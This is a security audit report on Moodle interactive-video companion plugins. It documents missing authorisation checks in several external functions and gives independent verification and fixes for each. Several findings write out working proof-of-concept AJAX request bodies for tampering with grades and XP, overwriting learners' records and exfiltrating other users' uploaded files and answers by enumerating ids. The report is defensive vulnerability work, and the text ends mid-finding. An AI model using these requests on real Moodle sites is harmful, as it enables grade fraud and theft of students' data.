# Security audit — mod_interactivevideo companion plugins

First audit 2026-08-11. Companion set re-inventoried and eleven plugins re-audited 2026-08-14.

These findings come from an adversarial review of the plugins that accompany `mod_interactivevideo`:
the nineteen `local_iv*` content types and `mod_flexbook`. Every candidate was re-examined by an
independent pass instructed to refute it; only those that survived are listed here.

They are reported separately from the `mod_interactivevideo` findings because they live in different
repositories and are yours to triage. Nothing here has been changed.

## What changed on 2026-08-14, and what did not

Four plugins arrived (`ivaudiotrack`, `ivplaylist`, `ivtranscript`, `ivvideotrack`) and seven were
replaced with new deliveries (`ivanalytics`, `ivcourseactivity`, `ivform`, `ivpoll`, `ivquestion`,
`ivquiz`, `ivreaction`). All eleven were audited from scratch, because the paid plugins are delivered
as zips and a delivery replaced the directory whole — there was no history to compare against. Each
now has a local git repository whose first commit is the release it arrived as, so the next delivery
will produce a diff instead of another full audit.

**The headline is that nothing was fixed.** Every finding from 2026-08-11 that was re-checked is
still present, at the same place:

| Plugin | Previously reported | Status on 2026-08-14 |
|---|---|---|
| `local_ivreaction` | 9 | all 9 still present; one is wider than recorded — the comment delete is site-wide, not activity-scoped |
| `local_ivform` | 3 re-checked | all 3 still present, unchanged |
| `local_ivanalytics` | 4 re-checked | all 4 still present; still ships compiled JS with no `amd/src` |

**And the four new plugins repeat the same pattern.** `local_ivplaylist` and `local_ivvideotrack`
each ship an endpoint that writes with `require_login()` as the only authorisation. That is the same
defect class as the 2026-08-11 report, in code written after it.

## What to look at first

The pattern behind almost every finding is the same one, and it is worth stating plainly: several of
these plugins expose external functions and `ajax.php` endpoints that perform **no authorisation at
all**, or that check a capability against a context the caller supplies and then act on a *different*
id the caller also supplies. A web service is reachable by any authenticated user regardless of which
course they are enrolled in, so an unchecked one is reachable site-wide.

`local_ivreaction`, `local_ivvideotrack` and `local_ivanalytics` account for most of the critical and
high entries and would each benefit from one pass over every file in `classes/external/` and
`ajax.php`, rather than fix-by-fix patching.

| Severity | Count |
|---|---|
| critical | 13 |
| high | 30 |
| medium | 25 |
| low | 47 |

| Plugin | critical | high | medium | low |
|---|---|---|---|---|
| `local_ivanalytics` | 2 | 3 | 3 | 5 |
| `local_ivaudiotrack` |  | 1 | 2 | 4 |
| `local_ivcourseactivity` |  | 2 | 4 | 5 |
| `local_ivform` | 2 | 1 | 2 | 3 |
| `local_ivplaylist` | 1 | 1 | 2 | 4 |
| `local_ivpoll` | 1 | 4 | 2 | 6 |
| `local_ivquestion` |  | 2 | 2 | 5 |
| `local_ivquiz` |  | 4 | 3 | 6 |
| `local_ivreaction` | 5 | 6 | 2 | 2 |
| `local_ivtranscript` |  | 1 | 1 | 3 |
| `local_ivvideotrack` | 2 | 5 | 2 | 4 |

---

## CRITICAL

### [local_ivanalytics] save_progress rewrites any user's completiondetails on any activity, with unclamped XP

**Where:** `ivanalytics/classes/external/save_progress.php:59, 76-133 (writes at 124-127)`  
**Verification verdict:** CONFIRMED (high confidence)

execute() performs require_login() with no course or cm (:59) and then, at :124-127, calls $DB->set_field('interactivevideo_completion', 'completiondetails', ..., ['cmid' => $record['cmid'], 'userid' => $record['userid']]) where both key values are read straight out of the JSON body (:61). There is no validate_context(), no require_capability(), no interactivevideo_util::resolve_instance_context(), and no interactivevideo_util::require_user_access(). The array it writes is built at :114-121 from $record['annotationid'], $record['validPercentage'] and $record['xp'] — the interaction id is never checked to belong to that activity or to be gradable, and the XP is never clamped. Contrast the mod's own path, which does both: locallib.php:605-609 throws 'unknown or non-gradable interaction id' and locallib.php:610-616 clamps xp to the interaction's configured maximum.

**How it fails:** Any authenticated user on the site — no enrolment in the target course, no role, only a valid session or a mobile token, since db/services.php:38-44 exposes the function with ajax => true and to MOODLE_OFFICIAL_MOBILE_SERVICE. POST to /lib/ajax/service.php with methodname local_ivanalytics_save_progress and args.logdata = {"action":"add","userid":<victim userid>,"cmid":<any interactivevideo instance id>,"annotationid":<a gradable item id already in that user's completeditems>,"completionid":0,"updatepercentage":1,"validPercentage":100,"completed":1,"xp":99999,"updatecompletionstate":0,"char1":"analytics","intg1":1,"char2":100,"char3":100,"text1":"[]","text2":"{}","text3":"[]","courseid":<n>}. Two effects. (1) Lines 109-113 filter the victim's existing detail entry for that annotationid out of the array before :122 appends the attacker's — so an attacker can delete a learner's recorded XP for any interaction, on any activity on the site, by sending a low validPercentage/zero xp. (2) The appended entry carries xp = 99999 unchecked. report_helper::sum_earned_xp() (classes/report_helper.php:376-391) adds (float)$detail->xp for every detail whose id is in completeditems, with no clamp; it is re-run on interactivevideo_completion.xp by the mod's own save_progress at locallib.php:670 the next time the learner completes anything, and unattended by the scheduled completion_reconciler at classes/completion_reconciler.php:166. So the injected value becomes the stored XP and, through report_helper::calculate_grade(), the gradebook grade — for the attacker (self-escalation) or for a victim (grade tampering). Because cmid is the instance id and nothing constrains it, the target activity can be in any course on the site.

**Suggested fix:** Derive authority from the object: [$cm, $context] = interactivevideo_util::resolve_instance_context($record['cmid']); require_login($cm->course, false, $cm); \core_external\external_api::validate_context($context); require_capability('mod/interactivevideo:view', $context); interactivevideo_util::require_user_access($record['userid'], $context, 'mod/interactivevideo:editreport'). Then verify the annotationid is a key of interactivevideo_util::get_completion_items($cm->instance) and clamp xp to its configured value, exactly as locallib.php:605-616 does. Better still, route the completion write through interactivevideo_util::save_progress() instead of touching the table.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivanalytics_save_progress (ivanalytics/classes/external/save_progress.php) lets ANY authenticated user rewrite the completiondetails of ANY user on ANY interactivevideo instance site-wide, with an unclamped XP value and an unverified interaction id.

Guards that exist, in full: `require_login()` at :59, with no course and no cm. Nothing else. No validate_context(), no require_capability(), no interactivevideo_util::resolve_instance_context(), no require_user_access(), no get_completion_lock(). db/services.php:38-44 publishes it as `type => write`, `ajax => true`, MOODLE_OFFICIAL_MOBILE_SERVICE, with no capabilities key. The whole request body is decoded at :61 and both key values of the write at :124-127 (`cmid`, `userid`) come from it. Because `cmid` here is the interactivevideo INSTANCE id and nothing constrains it, the target can be in any course on the site.

CORRECTION 1 — the exploitation mechanism for the destructive half is stated backwards. Lines :100-107 only set `$update` when the submitted `validPercentage` is strictly GREATER than the stored percentage for that annotationid, so a "low validPercentage" is silently ignored. The guard is nonetheless useless, because `validPercentage` is neither validated nor clamped: sending `"validPercentage": 999999` always wins the comparison, and `"completed": 0` then makes :117 store `xp => 0`. So an attacker zeroes a victim's XP for an interaction with a HIGH percentage plus completed=0, and inflates it with a HIGH percentage plus completed=1 and any `xp`. As a side effect :116 writes the bogus percentage (999999) into the detail.

CORRECTION 2 — the mod-side line numbers in the contrast are wrong. The gradable-id check that this endpoint bypasses is at interactivevideo/locallib.php:682-686 (`throw new \invalid_parameter_exception('unknown or non-gradable interaction id')`), the XP clamp at :688-694, and the recompute that propagates the injected value is at :748 (`sum_earned_xp`), not :670. The reconciler recomputes at classes/completion_reconciler.php:175 (dedupe path) and :354 (repair path), not :166.

CORRECTION 3 — scope caveat: the write is a `set_field`, so it is a silent no-op when the target user has no interactivevideo_completion row for that instance. The victim must already have recorded progress. This does not affect self-escalation.

Everything else in the claim verified as written:
- PARAM_TEXT does not defeat the payload. core\param::clean_param_value_text() (moodle 5.1 core: lib/classes/param.php:838) only strips tags; validate_param throws only when the cleaned string differs (:622). A tag-free JSON body is passed through byte-identical.
- Propagation to the stored xp column and the gradebook is real. locallib.php:726-737 rebuilds completiondetails keeping every entry whose id is not the toggled one, so the injected detail survives; :748 sums it via report_helper::sum_earned_xp (classes/report_helper.php:376-390, no clamp, only requires the id to be in completeditems); :755 writes `$record->xp`; :856-865 derives the gradebook rawgrade from that xp via report_helper::calculate_grade and calls grade_update. The `if ($markdone && $earnedxp < $storedxp)` floor at :750-753 does not clamp upward. completion_reconciler.php:354 re-derives xp the same way unattended.
- Self-escalation: the attacker completes one interaction legitimately (putting its id in their own completeditems), then calls this endpoint with that annotationid, a huge validPercentage, completed=1 and an arbitrary xp; their next legitimate toggle in the mod recomputes xp from the poisoned detail and pushes the inflated grade.

ADDITIONAL, same root cause, strengthens the finding: the identical absence of authorisation also covers the interactivevideo_log writes above it — :66 inserts a row with fully caller-controlled columns, and :70 calls `update_record('interactivevideo_log', ...)` on a caller-supplied `id`, so any authenticated user can also overwrite any other user's log row (H5P resume state, PDF page, analytics watch data) anywhere on the site. And the completion write bypasses interactivevideo_util::get_completion_lock(), so it can clobber a concurrent legitimate save.

Severity: critical stands under the stated rubric — any-authenticated-user cross-course write, plus trivial privilege escalation of a graded outcome.

**Severity:** none — critical confirmed

Read the complete external class (161 lines), db/services.php, the core param cleaning/validation path on the 5.1 checkout, and the mod's locallib.php save_progress plus report_helper and completion_reconciler. The finding's core mechanism and its primary file:line citations (save_progress.php :59, :61, :109-113, :114-121, :124-127) are all exactly as claimed. Two errors found and corrected: the described zeroing payload (a low validPercentage) is actually rejected by the :104 comparison — the attacker must send an arbitrarily HIGH unclamped percentage, which works because that value is itself unvalidated; and the mod-side contrast line numbers are off by roughly 80 lines (686/688-694/748 rather than 605-609/610-616/670, and reconciler 175 and 354 rather than 166). Added one scope caveat (set_field is a no-op without an existing completion row) and one aggravating fact (the same missing authorisation exposes arbitrary cross-user interactivevideo_log insert/update at :66 and :70, and the write bypasses the completion lock). Verdict: not refuted, severity unchanged.

</details>

---

### [local_ivanalytics] save_progress inserts and updates arbitrary interactivevideo_log rows, including other learners' stored answers

**Where:** `ivanalytics/classes/external/save_progress.php:59-74 (insert at 66, update at 70)`  
**Verification verdict:** CONFIRMED (high confidence)

After require_login() with no arguments (:59), :63 branches on $record['userid'] != 1 and then either inserts the decoded JSON wholesale into interactivevideo_log (:66) or calls $DB->update_record('interactivevideo_log', (object)$record) (:70) against $record['id'] (:69). The row id, userid, cmid, annotationid, completionid, attachments, intg1-6, char1-6 and text1-3 are all attacker-controlled; update_record filters to real columns but does not restrict which row or which columns. Nothing ties the row to the caller or to any activity the caller may touch. Per the domain facts, interactivevideo_log doubles as per-user storage for content types — H5P resume state, PDF page position, submitted answers in text1..3 — and the table also carries an attachments column that keys a learner's uploaded files.

**How it fails:** Any authenticated user, same reachability as above. Send args.logdata = {"action":"update","id":<any interactivevideo_log row id>,"userid":<self or victim>,"cmid":<any instance>,"annotationid":<any item>,"text1":"<replacement answer>","text2":"{}","text3":"[]","attachments":<other itemid>,"char1":"analytics","updatepercentage":0,"updatecompletionstate":0}. Row ids are small sequential integers, so enumeration is trivial. The attacker overwrites another learner's saved interaction state anywhere on the site: rewrite a submitted free-text or form answer before it is marked, reset an H5P resume state, or re-point the attachments item id so a learner's graded upload resolves to different files. Sending action 'add' with a victim userid instead fabricates analytics history attributed to that learner. The response at :146-148 echoes the record back, confirming the write. The same primitive forges the report counters — intg1 (views) and char3 (average percentage) are taken verbatim at :66/:70 and are what the instructor report at amd/src/main.js:960-976 sums into 'total views' and 'average percent watched'.

**Suggested fix:** Resolve the log row server-side and check against it: load the record by id, resolve its owning activity through interactivevideo_util::resolve_instance_context($row->cmid), require_login()/validate_context()/require_capability('mod/interactivevideo:view') against that module context, then interactivevideo_util::require_user_access($row->userid, $context, 'mod/interactivevideo:editreport'). Build the update payload from an explicit allowlist of columns rather than passing the decoded request object to update_record(), and force userid/cmid/annotationid to the values already on the row.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Correct as written except for the attachments sub-claim. `interactivevideo_log.attachments` is NOT the itemid that resolves files: `interactivevideo_pluginfile()` (interactivevideo/lib.php:521-535) uses the log ROW id as the file itemid, and backup/moodle2/backup_interactivevideo_stepslib.php:138 annotates `'attachments', 'id'`; the column value is read only by classes/privacy/provider.php:243. Replace that sentence with the stronger, verified consequence of the same primitive: because lib.php:527-534 authorises the `attachments`/`text1..3` areas by comparing the LOG ROW's own `userid` to `$USER->id` (falling back to `mod/interactivevideo:viewreport`), an attacker who rewrites a victim's row with `{"action":"update","id":<victim log id>,"userid":<attacker id>}` makes the victim's uploaded answer files readable to the attacker through the normal pluginfile URL — a cross-user file READ, not just a write. Everything else stands verbatim: db/services.php:38-44 declares `ajax => true` with no capabilities and also exposes the function on MOODLE_OFFICIAL_MOBILE_SERVICE; the only guards are validate_parameters (:55) and a bare require_login() (:59); update_record filters to real columns but constrains neither the row nor the columns; and the report-forgery path is exact (`log.views = x.intg1`, `log.averagePercentage = x.char3`, summed at amd/src/main.js:960-976).

**Severity:** none — critical is correct. Any authenticated user gets an unrestricted cross-course, cross-user write to interactivevideo_log (and, via the same call, to interactivevideo_completion.completiondetails), which is "any-authenticated-user write across courses" under the rubric.

VERIFIED — every guard that runs before the write was read.

1. Service definition, ivanalytics/db/services.php:38-44: 'local_ivanalytics_save_progress', type 'write', 'ajax' => true, 'services' => [MOODLE_OFFICIAL_MOBILE_SERVICE]. No 'capabilities' key (and core would not enforce one — it is advisory, used only by the admin UI). No 'loginrequired' => false. So the reachable gate is exactly: logged in + sesskey via /lib/ajax/service.php, or any mobile-service token. Any authenticated user on the site, no enrolment anywhere required.

2. classes/external/save_progress.php:52-74 — the complete guard set is self::validate_parameters() (:55) and a bare require_login() with no course/cm (:59). There is NO validate_context(), NO require_capability(), and no check tying $record to $USER. The client does send a contextid (amd/src/main.js: `contextid: M.cfg.contextid` in the Ajax.call), but execute() never reads it, so even that caller-supplied value is inert. This is the fleet's defect class in its purest form: nothing derives authority from the object.

3. Payload deliverability. execute_parameters (:42) declares logdata as PARAM_TEXT. PARAM_TEXT is strip_tags() only (moodle 5.2 core: lib/classes/param.php:848 ff., and the comment at :202 explicitly notes '<' and '>' are allowed). A JSON body with no <…> sequence survives cleaning byte-for-byte, so the attack payload arrives intact at json_decode (:61).

4. The write is unconstrained. pgsql_native_moodle_database.php:1378-1395 (moodle-502): update_record() drops keys that are not real columns, then calls update_record_raw keyed on the supplied 'id'. It restricts neither which row nor which of the row's columns are overwritten. $record['id'] at :69 is attacker-controlled; ids are sequential integers, so enumeration is trivial. insert_record (:66) is the same filtering with no ownership constraint.

5. Column list confirmed against mod/interactivevideo/db/install.xml:101-123 — userid, cmid, annotationid, completionid, attachments, intg1-6, char1-6, text1-3, timecreated, timemodified all exist and are all settable from the JSON.

6. The `$record['userid'] != 1` branch (:63, :77, :123) is the GUEST branch (Moodle's guest user id is 1; guests are steered to $SESSION at :129-131). Supplying a real victim userid therefore takes the database path, which is what the attacker wants.

7. Report forgery confirmed exactly as claimed, from the tracked source map (amd/build/main.min.js.map, ../src/main.js): the writer sends `intg1: advanced ? 1 : currentViews + 1` and `char3: ((averagePercentage * currentViews) + percentage) / (currentViews + 1)`, and the instructor report reads them back as `log.views = x.intg1 || 1` and `log.averagePercentage = x.char3 || 0`, which renderData (:960-976) folds into totalWeightedPercentage / watchedCount and the displayed average. So intg1/char3 are attacker-authoritative for the report.

8. Contrast proving intent — the mod's own log writer does all the work this one skips. mod/interactivevideo/ajax.php:251-268 (case 'save_log'): resolve_item_context($annotationid) → require_login($cm->course, false, $cm) → require_capability('mod/interactivevideo:view', $modulecontext) → interactivevideo_util::require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport'). Writing another learner's log through the mod needs :editreport; through this external function it needs nothing. Same table, same rows.

9. ADDITIONAL confirmed mechanism in the same function, not in the original finding and worth reporting separately: save_progress.php:76-134 writes interactivevideo_completion. With updatepercentage set, :78-81 reads completiondetails by the caller-supplied cmid+userid and :124-127 set_field()s a rebuilt completiondetails back on the same caller-supplied pair — including an `xp` value taken from $record['xp'] (:117) and a reportView string built by concatenation (:119-120). No capability check, no ownership check, and no interactivevideo_util::get_completion_lock($instanceid, $userid) despite the fleet rule that writers of that table hold it. That is a direct grade/XP write against any user on any instance, plus a lost-update race with the mod's own locked writer. Line 129 also dereferences $SESSION->ivprogress[$record['cmid']] unguarded for the guest branch.

10. Also note :136-143: updatecompletionstate builds a $course object from the caller-supplied courseid and calls completion_info::update_state() on the module resolved from the caller-supplied cmid — a completion state recalculation on an arbitrary activity, again with no check.

ONE CORRECTION (does not affect severity): the claim that re-pointing the `attachments` column makes a graded upload resolve to different files is not supported. interactivevideo_pluginfile() (interactivevideo/lib.php:521-535) resolves the attachments/text1..3 areas by LOG ROW ID as itemid, and backup_interactivevideo_stepslib.php:138 confirms it (`annotate_files('mod_interactivevideo', 'attachments', 'id')`). The `attachments` column value is read nowhere except classes/privacy/provider.php:243. The correct, stronger consequence is via `userid`: lib.php:527-534 loads the log row and allows the download when (int)$log->userid === (int)$USER->id, falling back to mod/interactivevideo:viewreport otherwise. Flipping a victim row's userid to the attacker's own id through this endpoint therefore converts the write primitive into a cross-user READ of that learner's uploaded answer files (requires the attacker to be able to enter that course, since lib.php:518 does require_login($course, true, $cm) — trivially satisfied by a classmate). Setting the row's cmid to a foreign instance instead makes lib.php:529 fail closed, i.e. it silently destroys the victim's evidence.

Everything else in the finding — reachability, payload, the insert and update primitives, the enumeration, the echoed confirmation at :146-148, and the report-counter forgery — holds exactly as stated.

</details>

---

### [local_ivform] local_ivform_download_submission_files: no login, no validate_context, no capability — any authenticated user zips any learner's uploaded files from any course

**Where:** `ivform/classes/external/download_submission_files.php:69-197 (checks: only validate_parameters at :73; file reads at :85, :92, :108; draft handoff at :140-158 and :175-195)`  
**Verification verdict:** CONFIRMED (high confidence)

STILL PRESENT — unchanged from the previous audit. execute() performs only self::validate_parameters(). There is no require_login(), no self::validate_context(), no require_capability() and no ownership test anywhere in the function. Both the file-area context (`$contextid`, used verbatim at :85, :92 and :108) and the item id (`$submissionid`, i.e. an interactivevideo_log row id, at :85; or `$submission['id']` from the caller's own JSON at :92/:112) are taken straight from the request. The component is likewise caller-chosen via `isflexbook` at :82. The function then zips whatever it found and republishes it into the CALLER's own user draft area (:140-155, :175-192), returning a draftfile.php URL that the caller is by definition entitled to fetch.

**How it fails:** Who: any authenticated user — a student in an unrelated course, or the guest account if guest login is enabled, since db/services.php:38-44 declares `ajax => true` without `loginrequired => false`, so core only demands isloggedin() + sesskey (lib/external/classes/external_api.php:216-225). What they send: a POST to /lib/ajax/service.php?sesskey=<own sesskey> with [{"index":0,"methodname":"local_ivform_download_submission_files","args":{"submissionid":<victim interactivevideo_log id>,"contextid":<victim module context id>,"filename":"x","options":"","fieldid":0,"isflexbook":false}}]. Both ids are small sequential integers and can simply be walked. What they get: {"url":"https://site/draftfile.php/<their own user context>/user/draft/<id>/x.zip"} containing every file a learner uploaded through a filemanager field of that form — CVs, ID scans, assignment attachments — from a course they are not enrolled in. This is a straight bypass of the ownership gate the fork already added to interactivevideo_pluginfile() (mod lib.php:527-535, which refuses a log-area file unless $log->userid === $USER->id or the caller holds mod/interactivevideo:viewreport): that gate is never consulted because the WS reads through get_file_storage() directly and re-serves via the draft area. Repeat over the id space to exfiltrate every learner file upload on the site.

**Suggested fix:** At the top of execute(): resolve the log row (`$DB->get_record($logtable, ['id' => $submissionid])`), derive the course module from `$log->cmid` with get_coursemodule_from_instance('interactivevideo', $log->cmid), take `context_module::instance($cm->id)` as the ONLY context, then `self::validate_context($context)` and require either `(int)$log->userid === (int)$USER->id` or `require_capability('mod/interactivevideo:viewreport', $context)`. Ignore the `contextid` parameter entirely (drop it from execute_parameters). For the multi-submission branch, run the same derivation per entry in `$options` and require every entry to resolve to the same course module.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivform_download_submission_files performs no authorisation of its own — only self::validate_parameters() at classes/external/download_submission_files.php:73. Core's own gate (loginrequired defaults true, lib/external/classes/external_api.php:216-225) supplies isloggedin() + require_sesskey() and nothing more, because db/services.php:38-44 declares ajax => true with no 'capabilities' entry. Every authority-bearing value is caller-supplied: the file-area context ($contextid, used verbatim at :85, :92, :108-115), the item id ($submissionid, an interactivevideo_log row id, at :85; or $submission['id'] out of the caller's own $options JSON at :92/:112), and the component (isflexbook at :82). The function zips whatever get_file_storage() returns and republishes it into the CALLER's own user draft area (:140-155 and :175-192), returning a draftfile.php URL the caller is by definition entitled to fetch. The title's "no login" should read "no require_login/validate_context/capability/ownership check in the function" — a session is required, but nothing beyond it.

SURVIVES. Verified by reading the whole file, db/services.php, core's call_external_function, classes/submitform_form.php and the fork's lib.php.

Every cited line number is exact:
- :73 self::validate_parameters — the only guard in execute() (:69-197). Confirmed by full read: no require_login(), no self::validate_context(), no require_capability(), no ownership/userid test anywhere.
- :85 / :92 / :108-115 pass $contextid straight into $fs->get_area_files(). file_storage applies no access control, so a foreign module context resolves normally.
- :82 $filecomponent = $isflexbook ? 'mod_flexbook' : 'mod_interactivevideo' — component is caller-chosen.
- :140-155 and :175-192 write the zip into context_user::instance($USER->id) / user / draft and return make_draftfile_url(). Confirmed.

Item-id semantics confirmed independently: classes/submitform_form.php:82-86 and :141-158 read and write the SAME area (component/'text1'/$data->submissionid) for filemanager and editor fields, so the itemid is an interactivevideo_log row id and the area holds a learner's uploaded files. Filenames are prefixed 'field-<id>_' (:96-105), which the WS strips at :119-123.

Service gate confirmed against core (moodle-501/public/lib/external/classes/external_api.php:215-225): loginrequired is absent from db/services.php so it defaults true, giving `if (!isloggedin()) throw servicerequireslogin; else require_sesskey();`. No capability is declared, so no further check runs. Any session — including guest where guest login is enabled, since isloggedin() is true for the guest user and a sesskey exists — reaches execute(). The exploitation path as written (POST to /lib/ajax/service.php with methodname local_ivform_download_submission_files and the caller's own sesskey) is correct.

The bypass claim against the fork's hardening is also correct. interactivevideo/lib.php:498-549: $logareas = ['attachments','text1','text2','text3'] and at :527-536 a log-area request loads the row, asserts $log->cmid === $cm->instance, and requires mod/interactivevideo:viewreport unless $log->userid === $USER->id. That gate lives in interactivevideo_pluginfile() and is never consulted here, because this WS reads through get_file_storage() directly and re-serves the bytes from the caller's own draft area. So the WS is a complete end-run around the ownership check the fork added.

Severity critical is right: any-authenticated-user cross-course read of learner file uploads, over small sequential integer ids.

Two additions worth folding into the write-up, both in the $submissionid == 0 branch and neither changing the severity:
1. :116 builds a directory path as $tempdir . '/' . $submission['name'] . ' - ' . $submission['id'] and mkdir()s it, with $submission['name'] taken raw from the caller's PARAM_RAW $options JSON — no clean_param(..., PARAM_FILE). A name containing path separators writes outside $tempdir (mkdir without recursion limits the reach, but it is unsanitised filesystem input from an unauthenticated-in-effect caller).
2. That branch has no ownership filter at all beyond the 'field-<fieldid>' filename substring test at :119-121, so one call with an $options array of many ids exfiltrates a whole cohort's uploads in a single zip rather than one at a time.

</details>

---

### [local_ivform] local_ivform_get_log: no login, no context validation, no capability — any authenticated user reads any other user's form submission in any course

**Where:** `ivform/classes/external/get_log.php:61-111 (checks: only validate_parameters at :63; query at :75-80; return at :108-110)`  
**Verification verdict:** CONFIRMED (high confidence)

STILL PRESENT — unchanged. execute() performs only self::validate_parameters(). No require_login, no validate_context, no require_capability, no comparison of `$params['userid']` against $USER->id. The DB lookup at :75-80 is keyed entirely on caller-supplied values: `userid`, `cmid` (the interactivevideo INSTANCE id) and `annotationid` (the item id). The whole record — including text1, text2 and text3, which hold the learner's typed answers as JSON — is json_encoded and returned at :109 as PARAM_RAW. The `contextid` parameter is never validated either; it is fed straight into file_rewrite_pluginfile_urls at :85, :93 and :101, so the caller also dictates which context the returned file URLs point at.

**How it fails:** Who: any authenticated user (guest included, same reasoning as the finding above). What they send: a POST to /lib/ajax/service.php with [{"index":0,"methodname":"local_ivform_get_log","args":{"userid":<victim user id>,"cmid":<interactivevideo instance id>,"annotationid":<form item id>,"contextid":1,"isflexbook":false}}]. All three ids are enumerable small integers; `char1 => 'form'` in the WHERE clause is the only filter and it is a constant. What they get: {"record":"{...,\"text1\":\"{...every answer the victim typed...}\"}"} — the complete submission of a named user, in any course, with no enrolment and no capability. This is the reader half of the same primitive as the file finding: enumerate userid across a class roster to harvest an entire cohort's answers, or target one user's free-text/date/selection answers directly. Note the record also carries userid, cmid, annotationid, completionid and timestamps, which then seed the file exfiltration above.

**Suggested fix:** Derive authority from the row, not the arguments: look the row up by id or by (cmid, annotationid), then `get_coursemodule_from_instance('interactivevideo', $record->cmid)` → `context_module::instance($cm->id)` → `self::validate_context($context)` → `require_login($cm->course, false, $cm)`, and allow the read only when `(int)$record->userid === (int)$USER->id`, otherwise `require_capability('mod/interactivevideo:viewreport', $context)`. Use that derived context for the three file_rewrite_pluginfile_urls calls and delete the `contextid` parameter.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Accurate as written, with one wording correction: the endpoint is NOT reachable unauthenticated. `db/services.php:31-37` omits `loginrequired`, and `external_api::external_function_info()` defaults it to true (`moodle 5.1 core: lib/external/classes/external_api.php:155-158`), so `call_external_function()` at :216-223 enforces `isloggedin()` + `require_sesskey()` before `execute()` runs. The title's "no login" should read "no `require_login`/enrolment/capability check inside `execute()`". Everything downstream of that gate is exactly as claimed: any authenticated session (guest included — `isloggedin()` is true for the guest account and `isguestuser()` is never checked) reads any user's form submission in any course. Additionally, because the function is registered in `MOODLE_OFFICIAL_MOBILE_SERVICE` (`db/services.php:36`), any mobile-token holder can call it over REST as well.

**Severity:** none — critical stands (any-authenticated-user cross-course read of another user's submitted answers)

READ AND CONFIRMED, line-for-line:

ivform/classes/external/get_log.php
- :61-69 `execute()` body begins with `self::validate_parameters()` and nothing else.
- A grep of the whole file for `require_login|validate_context|require_capability|has_capability|$USER` returns ZERO hits (exit 1). There is no guard of any kind — not even a `$params['userid'] === $USER->id` comparison.
- :75-80 `$DB->get_record($table, ['userid' => $params['userid'], 'cmid' => $params['cmid'], 'annotationid' => $params['annotationid'], 'char1' => 'form'])`. All three ids caller-supplied; `char1 => 'form'` is a constant literal, so it filters nothing an attacker cares about.
- :82-105 `$contextid` (caller-supplied, never `validate_context`'d) is passed as the context argument to three `file_rewrite_pluginfile_urls()` calls at :85, :93, :101 — the secondary claim holds.
- :108-110 the entire row is `json_encode`d and returned under `PARAM_RAW` (:120). No field filtering.

WHAT THE ROW CONTAINS (the impact claim):
- `classes/submitform_form.php:1103` `$text1 = json_encode($data);` where `$data` is the full processed submission array, assigned at :1108 `$data->text1 = $text1;` and written by `update_record` at :1110. `char1 = 'form'` is stamped at :995 and :1109. So `text1` really is the complete set of answers the learner typed, including file-field text. Confirmed the row also carries `userid`, `cmid`, `annotationid`, `completionid`, `timecreated`, `timemodified` per `mod_interactivevideo/db/install.xml` — which is the seed material the finding says it is.

AUTHORITY-FROM-THE-OBJECT RULE: this is the textbook violation. The row is located by (userid, instanceid, itemid) and no context is ever derived from it. The correct derivation exists and is unused — `interactivevideo_util::resolve_item_context()` / `resolve_instance_context()` in the mod's `locallib.php`.

INTENDED CALLER CONFIRMS THE MISSING CHECK IS A TEACHER GATE:
`amd/build/form_context.min.js.map` (source of `amd/src/form_context.js`, which is not shipped — only build output is present) defines `fetchSubmissionLog(context, userid = null)` calling `methodname: 'local_ivform_get_log'` with `getLogArgs(userid ?? context.userid)`. The explicit `userid` override exists solely so the report view can fetch a *different* user's submission — i.e. the privileged path — and the server-side capability check that should have accompanied it was never written. `getLogArgs()` also confirms the domain fact: `cmid: isflexbook ? self.cm : annotation.annotationid`, so on the IV path `cmid` is the instance id.

REFUTATION ATTEMPTS THAT FAILED:
1. Service flags — `'ajax' => true` (:35) permits the AJAX path; no `'capabilities'` key, and a `capabilities` entry is advisory in Moodle anyway (it drives the service-definition warning, not enforcement).
2. `loginrequired` default — real, and it is the only guard that exists, but it stops at "is someone logged in", not "may this someone read this row". Does not touch enrolment, course, or capability.
3. `char1 => 'form'` as an implicit scope — it is a constant, identical for every form submission site-wide.
4. `get_record` multiplicity — with default IGNORE_MISSING a multi-row match returns the first record rather than throwing, so it is not an obstacle either.
5. Guest exclusion — `isguestuser()` is never called anywhere in the path.

ONE INCIDENTAL DEFECT NOTICED WHILE VERIFYING (not part of this finding, low): `execute_parameters()` :47 writes `new external_value(PARAM_BOOL, VALUE_DEFAULT, false)` — the second constructor argument is `$desc` and the third is `$required`, so the description is set to the integer `VALUE_DEFAULT` and `$required` to `false`. It happens to behave as optional-with-null-default, but the argument order is wrong. Note the attacker can set `isflexbook: true` to pivot the same unguarded read onto `flexbook_log` (:73), widening the primitive to mod_flexbook submissions on sites that have it.

</details>

---

### [local_ivplaylist] local_ivplaylist_add lets any authenticated user write an interaction row into any interactive video on the site

**Where:** `ivplaylist/classes/external/add.php:52-84 (write at :79); registered at ivplaylist/db/services.php:31-37`  
**Verification verdict:** CONFIRMED (high confidence)

execute() calls validate_parameters() and require_login() and then inserts straight into interactivevideo_items. There is no validate_context(), no require_capability(), and db/services.php declares no `capabilities` key. Every id that decides WHICH object is written — annotationid (the interactivevideo instance id), cmid, courseid, contextid — is read out of the caller's own JSON blob at :61-79 and never checked against anything. The only server-side authority applied is 'you are logged in'. The function also reads the interactivevideo_defaults row for whatever courseid the caller names (:63-68) and returns its full contents in the response (:81-83).

**How it fails:** Caller: ANY authenticated user — a student, a self-registered account, or any holder of a Moodle mobile token, since the function is published to MOODLE_OFFICIAL_MOBILE_SERVICE. No enrolment in the target course is needed.

Send: POST /lib/ajax/service.php?sesskey=<own sesskey> with body [{"methodname":"local_ivplaylist_add","args":{"annotationdata":"{\"courseid\":7,\"cmid\":42,\"annotationid\":42,\"contextid\":999,\"title\":\"Playlist\",\"hascompletion\":1,\"xp\":100000,\"completiontracking\":\"manual\",\"intg1\":1,\"text1\":\"/mod/interactivevideo/view.php?id=13\",\"char1\":\"1\",\"char3\":\"1\"}"}}] where 42 is the interactivevideo INSTANCE id of a target activity in course 7, which the attacker is not enrolled in. (annotationdata is PARAM_TEXT, which is strip_tags() only — braces, quotes, digits and & all survive, so the JSON arrives intact as long as it contains no <...> sequence. That same strip_tags is the only reason `content` cannot carry markup.)

